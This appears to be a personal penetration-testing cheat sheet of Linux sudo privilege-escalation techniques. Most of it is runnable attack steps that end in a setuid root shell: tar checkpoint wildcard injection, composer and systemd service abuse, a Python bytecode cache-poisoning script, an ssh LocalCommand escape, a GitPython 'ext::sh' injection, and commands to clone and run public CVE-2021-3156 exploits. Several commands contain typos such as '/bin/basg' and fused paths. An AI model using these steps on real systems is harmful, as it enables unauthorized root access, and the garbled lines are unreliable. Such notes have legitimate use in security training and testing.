#### Sudo -l
- (ALL) NOPASSWD: /usr/bin/tar -czvf /tmp/backup.tar.gz *
	- [ ] Step-1
	`echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/<user>/shell.sh`  
	`echo "" > "--checkpoint-action=exec=sh shell.sh"`  
	`echo "" > --checkpoint=1`
	 - [ ] Step-2
	`sudo /usr/bin/tar -czvf /tmp/backup.tar.gz *`
- (root) NOPASSWD: /usr/local/bin/redis-status
	- [ ] Step - 1
		![[Screenshot 2026-10-24 at 01.57.29.png]]
	- [ ] Step -2			
		![[Screenshot 2026-10-24 at 01.59.03.png]]
- (root) NOPASSWD: /usr/bin/composer --working-dir\=/var/ww/html/lavita *
	- [ ] `echo '{"scripts":{"x":"chmod +s /bin/basg"}}' > composer.json`
	- [ ] `sudo -u root /usr/bin/composer --working-dir\=/var/www/html/lavita run-script x`
- (ALL) NOPASSWD: /bin/systemctl restart spiderbackup.service and (ALL) NOPASSWD: /bin/systemctl daemon-reload
	 - [ ] `nano /etc/systemd/system/spiderbackup.service`
		```
		[Unit]
		Description=Spider Society Backup Service
		After=network.target
		[Service]
		Type=simple
		ExecStart=chmod +s /usr/bin/bash
		User=root
		Group=root
		[Install]
		```
	- [ ] `sudo /bin/systemctl daemon-reload`
	- [ ] `sudo /bin/systemctl restart spiderbackup.service`
- (ALL) NOPASSWD: /usr/local/nagios/bin/nagios
	- [ ] `/usr/local/nagios/bin/nagios --version`
	- [ ] https://gist.github.com/xl7dev/322b0f85dc9f6a06573302c7de4f4249
	- [ ] `bash nagios-root-privesc.sh/usr/local/nagios/var/nagios.log`
- (root) NOPASSWD: /opt/extensiontool/extension_tool.py
	- [ ] https://hardsoftsecurity.es/index.php/2026/01/19/python-cache-poisoning-privesc-linux/
	- [ ] step - 1
		```
		cat > /tmp/exploit.py << 'EOF'
		import os
		os.system("cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash")
		EOF
		```
	- [ ] `python3 -m py_compile /tmp/exploit.py`
	- [ ] step -2
		```
		cat > /tmp/poison.py << 'PYEOF'
		import os, struct
		src   = "/opt/extensiontool/extension_utils.py"
		mypyc = "/tmp/__pycache__/exploit.cpython-312.pyc"
		tgt   = "/opt/extensiontool/__pycache__/extension_utils.cpython-312.pyc"
		s = os.stat(src)
		with open(mypyc, "rb") as f:
		    d = f.read()
		hdr = d[:4] + b'\x00\x00\x00\x00' + struct.pack("<I", int(s.st_mtime)) + struct.pack("<I", s.st_size & 0xFFFFFFFF)
		with open(tgt, "wb") as f:
		    f.write(hdr + d[16:])
		print("[+] done")
		PYEOF
		```
	- [ ] `python3 /tmp/poison.py`
	- [ ] `sudo /opt/extensiontool/extension_tool.py`
	- [ ] `/tmp/rootbash -p`
- (root) /usr/bin/ssh *
	- [ ] `sudo ssh -o PermitLocalCommand=yes -o LocalCommand=/bin/sh <user>@127.0.0.1`
- (root) /usr/bin/python3/opt/internal_apps/clone_changes/clone_prod_change.py *
	- [ ] security.snyk.io/vuln/SNYK-PYTHON-GITPYTHON-3113858
	- [ ] CVE-2022-24439
	- [ ] `nano /tmp/evil.sh`
		```
		#!/bin/bash
		chmod 4755 /bin/bash		
		```
	- [ ] `sudo /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py 'ext::sh -c bash% /tmp/evil.sh'`
#### Sudo --version
- [ ] `dpkg -l sudo 2>/dev/null`
- [ ] `rpm -q sudo 2>/dev/null`
- 1.9.17
	- [ ] https://www.exploit-db.com/exploits/52354
	- [ ] CVE-2025-32462
- legacy  1.8.2 -> 1.8.31p2 - stable 1.9.0 -> 1.9.5p1
	- [ ] Baron Samedit
	- blasty PoC
		- [ ] `git clone https://github.com/blasty/CVE-2021-3156.git`
		- [ ] `cd CVE-2021-3156`
		- [ ] `make`
		- [ ] `./sudo-hax-me-a-sandwich`
		- [ ] `./sudo-hax-me-a-sandwich 0`
	- worawit PoC
		- [ ] `git clone https://github.com/worawit/CVE-2021-3156.git`
		- [ ] `cd CVE-2021-3156`
		- [ ] `python3 exploit_nss.py`
		- [ ] `python3 exploit_defaults_mailer.py`